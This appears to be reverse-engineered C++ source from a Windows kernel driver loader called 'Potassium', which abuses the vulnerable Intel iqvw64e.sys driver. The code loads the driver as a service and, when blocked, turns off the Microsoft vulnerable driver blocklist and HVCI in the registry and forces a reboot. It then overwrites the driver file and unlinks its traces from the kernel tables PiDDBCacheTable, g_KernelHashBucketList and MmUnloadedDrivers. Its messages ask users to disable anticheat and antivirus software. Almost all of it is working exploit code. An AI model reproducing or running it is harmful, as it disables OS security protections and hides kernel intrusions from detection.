// @0x1400169b0..0x140018c85: Creates registry service key `SYSTEM\CurrentControlSet\Services\<rnd>`,
// acquires `SE_LOAD_DRIVER_PRIVILEGE` (`0xA`), calls `ZwLoadDriver`, and on `STATUS_IMAGE_CERT_REVOKED`
// (`0xC0000603` = Microsoft Vulnerable Driver Blocklist / HVCI) prompts to disable blocklist & HVCI in
// registry (`VulnerableDriverBlocklistEnable = 0`, `HypervisorEnforcedCodeIntegrity\Enabled = 0`) and reboot.
static NTSTATUS register_and_load_service_driver(const std::wstring& driver_path, const std::wstring& service_name) { // original: sub_1400169b0
    const std::wstring reg_path = L"SYSTEM\\CurrentControlSet\\Services\\" + service_name; // @0x140016a34
    const std::wstring image_path = L"\\??\\" + driver_path;                                // @0x140016a79

    HKEY hKey = nullptr;
    if (RegCreateKeyW(HKEY_LOCAL_MACHINE, reg_path.c_str(), &hKey) != ERROR_SUCCESS) {    // @0x140016aa2
        MessageBoxA(nullptr, "Can't create service key", "Driver", MB_ICONERROR);         // @0x140017019
        return 0xC0000001L;
    }
    const DWORD image_bytes = static_cast<DWORD>(image_path.size() * sizeof(wchar_t));
    if (RegSetKeyValueW(hKey, nullptr, L"ImagePath", REG_EXPAND_SZ, image_path.c_str(), image_bytes) != ERROR_SUCCESS) { // @0x140016c23
        RegCloseKey(hKey);
        RegDeleteTreeW(HKEY_LOCAL_MACHINE, reg_path.c_str());
        MessageBoxA(nullptr, "Can't create 'ImagePath' registry value", "Driver", MB_ICONERROR);
        return 0xC000014DL;
    }
    const DWORD svc_type = 1;                  // SERVICE_KERNEL_DRIVER (@0x140044e1c)
    if (RegSetKeyValueW(hKey, nullptr, L"Type", REG_DWORD, &svc_type, sizeof(svc_type)) != ERROR_SUCCESS) { // @0x140016e27
        RegCloseKey(hKey);
        RegDeleteTreeW(HKEY_LOCAL_MACHINE, reg_path.c_str());
        MessageBoxA(nullptr, "Can't create 'Type' registry value", "Driver", MB_ICONERROR);
        return 0xC000014DL;
    }
    RegCloseKey(hKey);                         // @0x140017029

    BOOLEAN was_enabled = FALSE;
    NTSTATUS st = RtlAdjustPrivilege(10, TRUE, FALSE, &was_enabled); // SE_LOAD_DRIVER_PRIVILEGE @0x140017081
    if (st < 0) {
        RegDeleteTreeW(HKEY_LOCAL_MACHINE, reg_path.c_str());
        MessageBoxA(nullptr, "Fatal error: Failed to acquire SE_LOAD_DRIVER_PRIVILEGE. Make sure you are running as administrator.", "Driver", MB_ICONERROR); // @0x140017433
        return st;
    }

    const std::wstring nt_svc = L"\\Registry\\Machine\\System\\CurrentControlSet\\Services\\" + service_name; // @0x1400177a9
    UNICODE_STRING us{};
    RtlInitUnicodeString(&us, nt_svc.c_str()); // @0x1400177ce
    st = ZwLoadDriver(&us);                    // @0x1400177da

    if (st == static_cast<NTSTATUS>(0xC0000603L)) { // @0x1400177e3: Microsoft vulnerable driver blocklist
        // @0x140017823..0x140017f24: SSE2 xorstr_ 3-paragraph MessageBox prompt (`MB_ICONINFORMATION = 0x40`)
        const std::string prompt =
            std::string("The Microsoft vulnerable driver blocklist has blocked Potassium from fully loading.\n\n") +
            "Potassium will now finish setting up and reboot your system.\n\n" +
            "We also recommend that you do a clean reboot if you intend on playing kernel-level anticheat protected games.";
        if (MessageBoxA(nullptr, prompt.c_str(), "Driver", MB_ICONINFORMATION) == IDOK) {
            HKEY hCi = nullptr;
            DWORD zero = 0;
            // @0x140017f32..0x140018156
            if (RegOpenKeyExA(HKEY_LOCAL_MACHINE, "SYSTEM\\CurrentControlSet\\Control\\CI\\Config", 0, KEY_SET_VALUE | KEY_WOW64_64KEY, &hCi) == ERROR_SUCCESS) {
                RegSetValueExA(hCi, "VulnerableDriverBlocklistEnable", 0, REG_DWORD, reinterpret_cast<const BYTE*>(&zero), sizeof(zero));
                RegCloseKey(hCi);
            }
            // @0x14001815c..0x140018465
            HKEY hHvci = nullptr;
            if (RegOpenKeyExA(HKEY_LOCAL_MACHINE, "SYSTEM\\CurrentControlSet\\Control\\DeviceGuard\\Scenarios\\HypervisorEnforcedCodeIntegrity", 0, KEY_SET_VALUE | KEY_WOW64_64KEY, &hHvci) == ERROR_SUCCESS) {
                RegSetValueExA(hHvci, "Enabled", 0, REG_DWORD, reinterpret_cast<const BYTE*>(&zero), sizeof(zero));
                RegCloseKey(hHvci);
            }
            // @0x14001846a..0x140018489: SE_SHUTDOWN_PRIVILEGE (19 = 0x13) -> ExitWindowsEx(EWX_REBOOT|EWX_FORCE = 0x12, 0)
            BOOLEAN shut_prev = FALSE;
            RtlAdjustPrivilege(19, TRUE, FALSE, &shut_prev);
            ExitWindowsEx(EWX_REBOOT | 0x10u /*EWX_FORCEIFHUNG*/, 0);
        }
    }

    if (st < 0) {
        if (st == static_cast<NTSTATUS>(0xC0000022L) || st == static_cast<NTSTATUS>(0xC0000428L)) {
            MessageBoxA(nullptr, "An anticheat/antivirus is blocking the driver from loading,\nplease disable them and try again.\n\nCommon anticheats include: Riot Vanguard, FACEIT", "Driver", MB_ICONERROR); // @0x1400189b8
        }
        if (RegDeleteTreeW(HKEY_LOCAL_MACHINE, reg_path.c_str()) != ERROR_SUCCESS) { // @0x1400189e9
            MessageBoxA(nullptr, "Can't delete service registry key after NtLoadDriver failure", "Driver", MB_ICONERROR); // @0x140018c13
        }
    }
    return st;
}

// @0x140018c90..0x14001950f: Unloads `iqvw64e.sys` service & deletes registry key
static NTSTATUS unload_and_delete_service_driver(const std::wstring& service_name) {
    const std::wstring nt_svc = L"\\Registry\\Machine\\System\\CurrentControlSet\\Services\\" + service_name;
    const std::wstring reg_path = L"SYSTEM\\CurrentControlSet\\Services\\" + service_name;
    UNICODE_STRING us{};
    RtlInitUnicodeString(&us, nt_svc.c_str()); // @0x1400190b8
    HKEY hKey = nullptr;
    if (RegOpenKeyW(HKEY_LOCAL_MACHINE, reg_path.c_str(), &hKey) == ERROR_SUCCESS) {
        RegCloseKey(hKey);
    }
    const NTSTATUS st = ZwUnloadDriver(&us);   // @0x140019345
    RegDeleteTreeW(HKEY_LOCAL_MACHINE, reg_path.c_str());
    if (st < 0) {
        MessageBoxA(nullptr, "Driver Unload Failed!", "Driver", MB_ICONERROR); // @0x140019463
    }
    return st;
}

// @0x14000c460..0x14000ca50: Closes `\\.\Nal`, unloads driver service, overwrites file with random
// bytes on disk (`std::wofstream` / `rand()`), and calls `_wremove`.
void intel_byovd_unload_and_wipe() { // original: sub_14000c460
    if (g_IntelDeviceHandle != INVALID_HANDLE_VALUE && g_IntelDeviceHandle != nullptr) { // @0x14000c487
        CloseHandle(g_IntelDeviceHandle);      // @0x14000c499
        g_IntelDeviceHandle = INVALID_HANDLE_VALUE;
    }
    const std::wstring svc = generate_random_driver_name();  // @0x14000c4a3
    if (unload_and_delete_service_driver(svc) < 0) {              // @0x14000c4ac /* original: sub_140018c90 */
        return;
    }
    const std::wstring path = build_temp_driver_path(); // @0x14000c4c9
    std::wofstream wf(path, std::ios::binary); // @0x14000c4f2
    if (!wf.is_open()) {
        MessageBoxA(nullptr, "Error opening driver file to dump random data inside the disk", "Driver", MB_ICONERROR); // @0x14000c72c
        return;
    }
    for (int i = 0; i < 1024; ++i) {
        wchar_t ch = static_cast<wchar_t>(rand() & 0xFF);
        wf.write(&ch, 1);                      // @0x14000c7ce
    }
    wf.close();
    _wremove(path.c_str());
}


// @0x140010050..0x1400105d1: `FindPatternAtKernel` (upstream: intel_driver::FindPatternAtKernel).
// Reads the range through the Nal CopyMemory IOCTL and scans it with a byte mask
// ('x' = compare, anything else = wildcard).  Returns a kernel VA or 0.
uint64_t find_pattern_at_kernel(uint64_t address, uint64_t length, const uint8_t* pattern, const char* mask) { // original: sub_140010050
    if (!address) {                                                   // @0x140010094
        MessageBoxA(nullptr, "No module address to find pattern", "Driver", MB_ICONERROR); // @0x1400101e4
        return 0;
    }
    if (length > 0x40000000ULL) {                                     // @0x1400100ab (`< 0x40000001` allowed)
        MessageBoxA(nullptr, "Can't find pattern, Too big section", "Driver", MB_ICONERROR); // @0x14001037e
        return 0;
    }

    uint8_t* section_data = new uint8_t[length];                      // @0x1400100bf (operator new[])
    memset(section_data, 0, length);                                  // @0x1400100d4
    if (!intel_nal_copy_memory(section_data, reinterpret_cast<void*>(address), length)) { // @0x1400100ef /* original: sub_14000cad0 */
        MessageBoxA(nullptr, "Read failed in FindPatternAtKernel", "Driver", MB_ICONERROR); // @0x140010521
        delete[] section_data;                                        // @0x14001053e
        return 0;
    }

    const size_t mask_length = strlen(mask);                          // @0x14001013f
    uint64_t result = 0;
    if (length != mask_length) {                                      // @0x140010164
        for (uint64_t i = 0; i < length - mask_length; ++i) {         // @0x1400101a0
            bool matched = true;
            for (size_t j = 0; j < mask_length; ++j) {                // @0x1400101c0
                if (mask[j] == 'x' && section_data[i + j] != pattern[j]) {
                    matched = false;
                    break;
                }
            }
            if (matched) {                                            // @0x140010530
                result = address + i;
                break;
            }
        }
    }
    delete[] section_data;                                            // @0x140010512
    return result;
}

// @0x1400105e0..0x1400109c1: `FindSectionAtKernel` (upstream: intel_driver::FindSectionAtKernel).
// Reads the first 0x1000 bytes of a kernel module, walks IMAGE_SECTION_HEADER[] and
// returns module_base + VirtualAddress for the named section plus its VirtualSize.
uint64_t find_section_at_kernel(const char* section_name, uint64_t module_base, uint32_t* size) { // original: sub_1400105e0
    if (!module_base) return 0;                                       // @0x14001060a (silent in B3)

    uint8_t headers[0x1000];                                          // @0x140010630
    if (!intel_nal_copy_memory(headers, reinterpret_cast<void*>(module_base), sizeof(headers))) { // @0x14001063e /* original: sub_14000cad0 */
        MessageBoxA(nullptr, "Can't read module headers", "Driver", MB_ICONERROR); // @0x14001077c
        return 0;
    }

    const auto* dos = reinterpret_cast<const IMAGE_DOS_HEADER*>(headers);
    const auto* nt_headers = reinterpret_cast<const IMAGE_NT_HEADERS64*>(headers + dos->e_lfanew); // @0x140010799
    const auto* sections = IMAGE_FIRST_SECTION(nt_headers);
    const size_t name_length = strlen(section_name);                  // @0x1400107c1

    for (WORD i = 0; i < nt_headers->FileHeader.NumberOfSections; ++i) { // @0x1400107cc
        const IMAGE_SECTION_HEADER& section = sections[i];
        if (memcmp(section.Name, section_name, name_length) == 0 &&   // @0x1400107d9
            strlen(reinterpret_cast<const char*>(section.Name)) == name_length) { // @0x1400107e6
            if (!section.VirtualAddress || !section.Misc.VirtualSize) break; // @0x140010816
            if (size) *size = section.Misc.VirtualSize;               // @0x140010824
            return module_base + section.VirtualAddress;              // @0x14001082b
        }
    }
    MessageBoxA(nullptr, "Can't find section", "Driver", MB_ICONERROR); // @0x140010922
    return 0;
}

// Upstream `FindPatternInSectionAtKernel`.  B3's compiler inlined it at every call
// site (all call sites are a FindSectionAtKernel + FindPatternAtKernel pair), so it
// has no standalone VA in the binary.
static uint64_t find_pattern_in_section(const char* section_name, uint64_t module_base,
                                        const uint8_t* pattern, const char* mask) {
    uint32_t section_size = 0;
    const uint64_t section = find_section_at_kernel(section_name, module_base, &section_size);
    return find_pattern_at_kernel(section, section_size, pattern, mask);
}

// @0x14000f1c0..0x14001004f: Clears `iqvw64e.sys` from `ntoskrnl!PiDDBCacheTable`
// (upstream: intel_driver::ClearPiDDBCacheTable).  The driver's TimeDateStamp is
// the fixed iqvw64e.sys value 0x5284EAC3; every MessageBox string below was
// decoded from the xorstr-encoded argument at the annotated VA.
bool clear_piddb_cache_table() { // original: sub_14000f1c0
    // Pattern bodies live at @0x140044c10..@0x140044d07; masks at @0x140044be0..@0x140044cf0.
    // Pattern 1 decode (disp32/rel32 bytes are masked): mov ebx,eax;
    // test eax,eax; js rel32; mov rax,gs:[imm32]; inc word ptr [rax+disp32];
    // mov dl,1; lea rcx,[rip+disp32]; call rel32; mov r8,[rax]; and al,imm8
    static constexpr uint8_t kLockPattern1[] = { // @0x140044c10
        0x8B, 0xD8, 0x85, 0xC0, 0x0F, 0x88, 0x00, 0x00, 0x00, 0x00,
        0x65, 0x48, 0x8B, 0x04, 0x25, 0x00, 0x00, 0x00, 0x00,
        0x66, 0xFF, 0x88, 0x00, 0x00, 0x00, 0x00,
        0xB2, 0x01, 0x48, 0x8D, 0x0D, 0x00, 0x00, 0x00, 0x00,
        0xE8, 0x00, 0x00, 0x00, 0x00, 0x4C, 0x8B, 0x00, 0x24,
    };
    // Pattern 2 decode: mov rcx,[rip+disp32]; test rcx,rcx; jne rel32;
    // lea rcx,[rip+disp32]; call rel32; call rel32 (tail byte)
    static constexpr uint8_t kLockPattern2[] = { // @0x140044c70 (Windows 22449+)
        0x48, 0x8B, 0x0D, 0x00, 0x00, 0x00, 0x00,
        0x48, 0x85, 0xC9, 0x0F, 0x85, 0x00, 0x00, 0x00, 0x00,
        0x48, 0x8D, 0x0D, 0x00, 0x00, 0x00, 0x00,
        0xE8, 0x00, 0x00, 0x00, 0x00, 0xE8,
    };
    // Pattern 3 decode: mov ebx,eax; test eax,eax; js rel32;
    // mov rax,gs:[imm32]; lea rcx,[rip+disp32]; mov dl,1;
    // inc word ptr [rax+disp32]; nop; call rel32; mov r8,[rax]; and al,imm8
    static constexpr uint8_t kLockPattern3[] = { // @0x140044cc0 (Windows 26100.1000)
        0x8B, 0xD8, 0x85, 0xC0, 0x0F, 0x88, 0x00, 0x00, 0x00, 0x00,
        0x65, 0x48, 0x8B, 0x04, 0x25, 0x00, 0x00, 0x00, 0x00,
        0x48, 0x8D, 0x0D, 0x00, 0x00, 0x00, 0x00,
        0xB2, 0x01, 0x66, 0xFF, 0x88, 0x00, 0x00, 0x00, 0x00,
        0x90, 0xE8, 0x00, 0x00, 0x00, 0x00, 0x4C, 0x8B, 0x00, 0x24,
    };
    // Cache-table anchor: add dx,dx; lea rcx,[rip+disp32]
    static constexpr uint8_t kCachePattern[] = { // @0x140044c48
        0x66, 0x03, 0xD2, 0x48, 0x8D, 0x0D,
    };
    // Fallback anchor: mov rdi,rcx; xor eax,eax; lea rcx,[rip+disp32]
    static constexpr uint8_t kCachePatternFallback[] = { // @0x140044d00
        0x48, 0x8B, 0xF9, 0x33, 0xC0, 0x48, 0x8D, 0x0D,
    };

    uint64_t PiDDBLockPtr = find_pattern_in_section("PAGE", g_NtOsKrnlBase,
        kLockPattern1, "xxxxxx????xxxxx????xxx????xxxxx????x????xx?x"); // @0x14000f21a
    uint64_t PiDDBCacheTablePtr = find_pattern_in_section("PAGE", g_NtOsKrnlBase,
        kCachePattern, "xxxxxx");                                      // @0x14000f251

    if (PiDDBLockPtr == 0) {                                           // @0x14000f26c
        PiDDBLockPtr = find_pattern_in_section("PAGE", g_NtOsKrnlBase,
            kLockPattern2, "xxx????xxxxx????xxx????x????x");           // @0x14000f291
        if (PiDDBLockPtr != 0) {
            PiDDBLockPtr += 0x10;                                      // @0x14000f307
        } else {
            PiDDBLockPtr = find_pattern_in_section("PAGE", g_NtOsKrnlBase,
                kLockPattern3, "xxxxxx????xxxxx????xxx????xxxxx????xx????xx?x"); // @0x14000f2d1
            if (PiDDBLockPtr == 0) {
                MessageBoxA(nullptr, "Warning PiDDBLock not found", "Driver", MB_ICONERROR); // @0x14000f3f6
                return false;
            }
            PiDDBLockPtr += 0x13;                                  // @0x14000f40b
        }
    } else {
        PiDDBLockPtr += 0x1c;                                      // @0x14000f2a0
    }

    if (PiDDBCacheTablePtr == 0) {                                     // @0x14000f42f
        PiDDBCacheTablePtr = find_pattern_in_section("PAGE", g_NtOsKrnlBase,
            kCachePatternFallback, "xxxxxxxx");                        // @0x14000f46c
        if (PiDDBCacheTablePtr == 0) {
            MessageBoxA(nullptr, "Warning PiDDBCacheTable not found", "Driver", MB_ICONERROR); // @0x14000f5ec
            return false;
        }
        PiDDBCacheTablePtr += 2;                                       // @0x14000f480
    }

    // ResolveRelativeAddress(PiDDBLockPtr, 3, 7) / (PiDDBCacheTablePtr, 6, 10)
    int32_t displacement = 0;
    uint64_t PiDDBLock = 0;
    if (intel_nal_copy_memory(&displacement, reinterpret_cast<void*>(PiDDBLockPtr + 3), sizeof(displacement))) { // @0x14000f62e /* original: sub_14000cad0 */
        PiDDBLock = PiDDBLockPtr + 7 + displacement;                   // @0x14000f638
    }
    uint64_t PiDDBCacheTable = 0;
    if (intel_nal_copy_memory(&displacement, reinterpret_cast<void*>(PiDDBCacheTablePtr + 6), sizeof(displacement))) { // @0x14000f659 /* original: sub_14000cad0 */
        PiDDBCacheTable = PiDDBCacheTablePtr + 10 + displacement;      // @0x14000f663
    }

    if (!kernel_ex_acquire_resource_exclusive(reinterpret_cast<void*>(PiDDBLock))) {          // @0x14000f681 /* original: sub_14000e280 */
        MessageBoxA(nullptr, "Can't lock PiDDBCacheTable", "Driver", MB_ICONERROR); // @0x14000f7a2
        return false;
    }

    // Lookup key: LIST_ENTRY zeroed, DriverName = random driver name, TimeDateStamp = 0x5284EAC3.
    const std::wstring driver_name = generate_random_driver_name();                  // @0x14000f7ba
    nt::PiDDBCacheEntry lookup{};
    lookup.DriverName.Buffer = const_cast<PWSTR>(driver_name.c_str());
    lookup.DriverName.Length = static_cast<USHORT>(driver_name.size() * sizeof(wchar_t)); // @0x14000f7f1 (wcslen*2)
    lookup.DriverName.MaximumLength = static_cast<USHORT>(lookup.DriverName.Length + sizeof(wchar_t));
    lookup.TimeDateStamp = 0x5284EAC3;                                 // @0x14000f7f8

    auto* found = static_cast<nt::PiDDBCacheEntry*>(
        kernel_rtl_lookup_avl_element(reinterpret_cast<void*>(PiDDBCacheTable), &lookup)); // @0x14000f80c
    if (!found) {
        MessageBoxA(nullptr, "Not found in cache", "Driver", MB_ICONERROR); // @0x14000f927
        kernel_ex_release_resource(reinterpret_cast<void*>(PiDDBLock));
        return false;
    }

    // Unlink List: prev = entry->List.Blink, next = entry->List.Flink.
    LIST_ENTRY* prev = nullptr;
    if (!intel_nal_copy_memory(&prev,
            reinterpret_cast<uint8_t*>(found) + offsetof(nt::PiDDBCacheEntry, List) + offsetof(LIST_ENTRY, Blink),
            sizeof(prev))) {                                           // @0x14000f94e
        MessageBoxA(nullptr, "Can't get prev entry", "Driver", MB_ICONERROR); // @0x14000fa65
        kernel_ex_release_resource(reinterpret_cast<void*>(PiDDBLock));
        return false;
    }
    LIST_ENTRY* next = nullptr;
    if (!intel_nal_copy_memory(&next,
            reinterpret_cast<uint8_t*>(found) + offsetof(nt::PiDDBCacheEntry, List) + offsetof(LIST_ENTRY, Flink),
            sizeof(next))) {                                           // @0x14000fa8b
        MessageBoxA(nullptr, "Can't get next entry", "Driver", MB_ICONERROR); // @0x14000fba2
        kernel_ex_release_resource(reinterpret_cast<void*>(PiDDBLock));
        return false;
    }
    if (!intel_nal_copy_memory(reinterpret_cast<uint8_t*>(prev) + offsetof(LIST_ENTRY, Flink),
            &next, sizeof(next))) {                                    // @0x14000fbc9
        MessageBoxA(nullptr, "Can't set next entry", "Driver", MB_ICONERROR); // @0x14000fce0
        kernel_ex_release_resource(reinterpret_cast<void*>(PiDDBLock));
        return false;
    }
    if (!intel_nal_copy_memory(reinterpret_cast<uint8_t*>(next) + offsetof(LIST_ENTRY, Blink),
            &prev, sizeof(prev))) {                                    // @0x14000fd0b
        MessageBoxA(nullptr, "Can't set prev entry", "Driver", MB_ICONERROR); // @0x14000fe22
        kernel_ex_release_resource(reinterpret_cast<void*>(PiDDBLock));
        return false;
    }

    if (!kernel_rtl_delete_avl_element(reinterpret_cast<void*>(PiDDBCacheTable), found)) { // @0x14000fe41 /* original: sub_14000ea20 */
        MessageBoxA(nullptr, "Can't delete from PiDDBCacheTable", "Driver", MB_ICONERROR); // @0x14000ffbd
        kernel_ex_release_resource(reinterpret_cast<void*>(PiDDBLock));
        return false;
    }

    // Decrement RTL_AVL_TABLE::DeleteCount (B3 offset +0x40).
    ULONG delete_count = 0;
    intel_nal_copy_memory(&delete_count,
        reinterpret_cast<uint8_t*>(PiDDBCacheTable) + offsetof(nt::RTL_AVL_TABLE, DeleteCount),
        sizeof(delete_count));                                         // @0x14000ffff
    if (delete_count != 0) {
        --delete_count;
        intel_nal_copy_memory(
            reinterpret_cast<uint8_t*>(PiDDBCacheTable) + offsetof(nt::RTL_AVL_TABLE, DeleteCount),
            &delete_count, sizeof(delete_count));                      // @0x14001001d
    }

    kernel_ex_release_resource(reinterpret_cast<void*>(PiDDBLock));                 // @0x140010025
    return true;
}

// @0x1400109c0..0x1400137ff: Clears the driver's entry from `ci.dll!g_KernelHashBucketList`
// (upstream: intel_driver::ClearKernelHashBucketList).  Signature bodies live at
// @0x140044d30 (@0x140044d18 mask) and @0x140044d48 (@0x140044d44 mask).
bool clear_kernel_hash_bucket_list() { // original: sub_1400109c0
    // Bucket-list anchor: mov rbx,[rip+disp32]; jmp +0;
    // test dword ptr [rbx+0x40],0x2000
    static constexpr uint8_t kBucketListPattern[] = { // @0x140044d30
        0x48, 0x8B, 0x1D, 0x00, 0x00, 0x00, 0x00, 0xEB, 0x00, 0xF7, 0x43, 0x40, 0x00, 0x20, 0x00, 0x00,
    };
    static constexpr uint8_t kHashCacheLockPattern[] = { 0x48, 0x8D, 0x0D }; // @0x140044d48

    const uint64_t ci = get_kernel_module_address("ci.dll");                       // @0x140010a1b
    if (!ci) {
        MessageBoxA(nullptr, "Can't Find ci.dll module address", "Driver", MB_ICONERROR); // @0x140010b4a
        return false;
    }

    uint32_t section_size = 0;
    const uint64_t section = find_section_at_kernel("PAGE", ci, &section_size); // @0x140010bc3
    const uint64_t signature = find_pattern_at_kernel(section, section_size,
        kBucketListPattern, "xxx????x?xxxxxxx");                       // @0x140010bdc
    if (!signature) {
        MessageBoxA(nullptr, "Can't Find g_KernelHashBucketList", "Driver", MB_ICONERROR); // @0x140010d1c
        return false;
    }

    const uint64_t signature2 = find_pattern_at_kernel(signature - 0x32, 0x32,
        kHashCacheLockPattern, "xxx");                                 // @0x140010d89
    if (!signature2) {
        MessageBoxA(nullptr, "Can't Find g_HashCacheLock", "Driver", MB_ICONERROR); // @0x140010ed2
        return false;
    }

    int32_t displacement = 0;
    uint64_t kernel_hash_bucket_list = 0;
    if (intel_nal_copy_memory(&displacement, reinterpret_cast<void*>(signature + 3), sizeof(displacement))) { // @0x140010ed6 /* original: sub_14000cad0 */
        kernel_hash_bucket_list = signature + 7 + displacement;        // @0x140010ee0
    }
    uint64_t hash_cache_lock = 0;
    if (intel_nal_copy_memory(&displacement, reinterpret_cast<void*>(signature2 + 3), sizeof(displacement))) { // @0x140010f01 /* original: sub_14000cad0 */
        hash_cache_lock = signature2 + 7 + displacement;               // @0x140010f0b
    }
    if (!kernel_hash_bucket_list || !hash_cache_lock) {
        MessageBoxA(nullptr, "Can't Find g_HashCache relative address", "Driver", MB_ICONERROR); // @0x140011261
        return false;
    }

    if (!kernel_ex_acquire_resource_exclusive(reinterpret_cast<void*>(hash_cache_lock))) {    // @0x140010f35 /* original: sub_14000e280 */
        MessageBoxA(nullptr, "Can't lock g_HashCacheLock", "Driver", MB_ICONERROR); // @0x1400110f2
        return false;
    }

    uint64_t prev = kernel_hash_bucket_list;                           // @0x14001105d
    uint64_t entry = 0;
    if (!intel_nal_copy_memory(&entry, reinterpret_cast<void*>(prev), sizeof(entry))) { // @0x14001107d /* original: sub_14000cad0 */
        MessageBoxA(nullptr, "Failed to read first g_KernelHashBucketList entry!", "Driver", MB_ICONERROR); // @0x1400116ba
        if (!kernel_ex_release_resource(reinterpret_cast<void*>(hash_cache_lock))) { // original: sub_14000e660
            MessageBoxA(nullptr, "Failed to release g_KernelHashBucketList lock!", "Driver", MB_ICONERROR); // @0x140011a03
        }
        return false;
    }
    if (!entry) {
        MessageBoxA(nullptr, "g_KernelHashBucketList looks empty!", "Driver", MB_ICONERROR); // @0x140011a26
        if (!kernel_ex_release_resource(reinterpret_cast<void*>(hash_cache_lock))) { // original: sub_14000e660
            MessageBoxA(nullptr, "Failed to release g_KernelHashBucketList lock!", "Driver", MB_ICONERROR); // @0x140011a03
        }
        return true;
    }

    const std::wstring driver_name = generate_random_driver_name();                  // @0x1400116f2
    const std::wstring search_path = build_temp_driver_path();                  // @0x1400116fc
    const size_t expected_length = (search_path.length() - 2) * 2;     // @0x14001170e

    while (entry != 0) {
        USHORT name_length = 0;
        if (!intel_nal_copy_memory(&name_length,
                reinterpret_cast<void*>(entry + offsetof(nt::HashBucketEntry, DriverName) +
                                        offsetof(UNICODE_STRING, Length)),
                sizeof(name_length)) || name_length == 0) {            // @0x140011738
            MessageBoxA(nullptr, "Failed to read g_KernelHashBucketList entry text len!", "Driver", MB_ICONERROR); // @0x14001347b
            if (!kernel_ex_release_resource(reinterpret_cast<void*>(hash_cache_lock))) { // original: sub_14000e660
                MessageBoxA(nullptr, "Failed to release g_KernelHashBucketList lock!", "Driver", MB_ICONERROR); // @0x140011a03
            }
            return false;
        }

        if (expected_length == name_length) {
            wchar_t* name_buffer = nullptr;
            if (!intel_nal_copy_memory(&name_buffer,
                    reinterpret_cast<void*>(entry + offsetof(nt::HashBucketEntry, DriverName) +
                                            offsetof(UNICODE_STRING, Buffer)),
                    sizeof(name_buffer)) || !name_buffer) {            // @0x140011771
                MessageBoxA(nullptr, "Failed to read g_KernelHashBucketList entry text ptr!", "Driver", MB_ICONERROR); // @0x140012d33
                if (!kernel_ex_release_resource(reinterpret_cast<void*>(hash_cache_lock))) { // original: sub_14000e660
                    MessageBoxA(nullptr, "Failed to release g_KernelHashBucketList lock!", "Driver", MB_ICONERROR); // @0x140012afc
                }
                return false;
            }

            auto name = std::make_unique<wchar_t[]>(static_cast<ULONG64>(name_length) / 2ULL + 1ULL); // @0x1400117a5
            if (!intel_nal_copy_memory(name.get(), name_buffer, name_length)) { // @0x1400117ca /* original: sub_14000cad0 */
                MessageBoxA(nullptr, "Failed to read g_KernelHashBucketList entry text!", "Driver", MB_ICONERROR); // @0x140012964
                if (!kernel_ex_release_resource(reinterpret_cast<void*>(hash_cache_lock))) { // original: sub_14000e660
                    MessageBoxA(nullptr, "Failed to release g_KernelHashBucketList lock!", "Driver", MB_ICONERROR); // @0x1400126b0
                }
                return false;
            }

            const size_t find_result = std::wstring(name.get()).find(driver_name); // @0x1400117f5..@0x140011807
            if (find_result != std::wstring::npos) {
                uint64_t next = 0;
                if (!intel_nal_copy_memory(&next, reinterpret_cast<void*>(entry), sizeof(next))) { // @0x140011a58 /* original: sub_14000cad0 */
                    MessageBoxA(nullptr, "Failed to read g_KernelHashBucketList next entry ptr!", "Driver", MB_ICONERROR); // @0x140011c67
                    if (!kernel_ex_release_resource(reinterpret_cast<void*>(hash_cache_lock))) { // original: sub_14000e660
                        MessageBoxA(nullptr, "Failed to release g_KernelHashBucketList lock!", "Driver", MB_ICONERROR); // @0x140011dff
                    }
                    return false;
                }
                if (!intel_nal_copy_memory(reinterpret_cast<void*>(prev), &next, sizeof(next))) { // @0x140011e20 /* original: sub_14000cad0 */
                    MessageBoxA(nullptr, "Failed to write g_KernelHashBucketList prev entry ptr!", "Driver", MB_ICONERROR); // @0x14001202f
                    if (!kernel_ex_release_resource(reinterpret_cast<void*>(hash_cache_lock))) { // original: sub_14000e660
                        MessageBoxA(nullptr, "Failed to release g_KernelHashBucketList lock!", "Driver", MB_ICONERROR); // @0x1400121c7
                    }
                    return false;
                }
                if (!kernel_ex_free_pool(entry)) {                           // @0x1400121df /* original: sub_14000d330 */
                    MessageBoxA(nullptr, "Failed to clear g_KernelHashBucketList entry pool!", "Driver", MB_ICONERROR); // @0x1400123ee
                    if (!kernel_ex_release_resource(reinterpret_cast<void*>(hash_cache_lock))) { // original: sub_14000e660
                        MessageBoxA(nullptr, "Failed to release g_KernelHashBucketList lock!", "Driver", MB_ICONERROR); // @0x140012586
                    }
                    return false;
                }
                if (!kernel_ex_release_resource(reinterpret_cast<void*>(hash_cache_lock))) { // @0x14001259d /* original: sub_14000e660 */
                    MessageBoxA(nullptr, "Failed to release g_KernelHashBucketList lock!", "Driver", MB_ICONERROR); // @0x140012afc
                    return false;
                }
                return true;
            }
        }

        prev = entry;                                                  // @0x140011826
        if (!intel_nal_copy_memory(&entry, reinterpret_cast<void*>(entry), sizeof(entry))) { // @0x14001183c /* original: sub_14000cad0 */
            MessageBoxA(nullptr, "Failed to read g_KernelHashBucketList next entry!", "Driver", MB_ICONERROR); // @0x1400130d7
            if (!kernel_ex_release_resource(reinterpret_cast<void*>(hash_cache_lock))) { // original: sub_14000e660
                MessageBoxA(nullptr, "Failed to release g_KernelHashBucketList lock!", "Driver", MB_ICONERROR); // @0x140011a03
            }
            return false;
        }
    }

    if (!kernel_ex_release_resource(reinterpret_cast<void*>(hash_cache_lock))) {    // @0x140013101 /* original: sub_14000e660 */
        MessageBoxA(nullptr, "Failed to release g_KernelHashBucketList lock!", "Driver", MB_ICONERROR); // @0x140011a03
    }
    return false;
}

// @0x14000d810..0x14000e27f: Clears the driver name length in the
// `ntoskrnl!MmUnloadedDrivers` entry of our mapped driver (upstream:
// intel_driver::ClearMmUnloadedDrivers).  The device object is found through
// SystemExtendedHandleInformation (class 0x40) by matching the current process
// id and `g_IntelDeviceHandle`, then DeviceObject->DriverObject->DriverSection
// (+0x8/+0x8/+0x28) leads to the section's UNICODE_STRING at +0x58; zeroing
// Length stops MiRememberUnloadedDriver from recording the driver.
bool clear_mm_unloaded_drivers() { // original: sub_14000d810
    ULONG buffer_size = 0;
    void* buffer = nullptr;

    // @0x14000d843..@0x14000d8ab: NtQuerySystemInformation(SystemExtendedHandleInformation)
    NTSTATUS status = ZwQuerySystemInformation(
        static_cast<SYSTEM_INFORMATION_CLASS>(nt::SystemExtendedHandleInformation),
        buffer, buffer_size, &buffer_size);
    while (status == static_cast<NTSTATUS>(0xC0000004L)) {            // STATUS_INFO_LENGTH_MISMATCH
        if (buffer) VirtualFree(buffer, 0, MEM_RELEASE);              // @0x14000d870
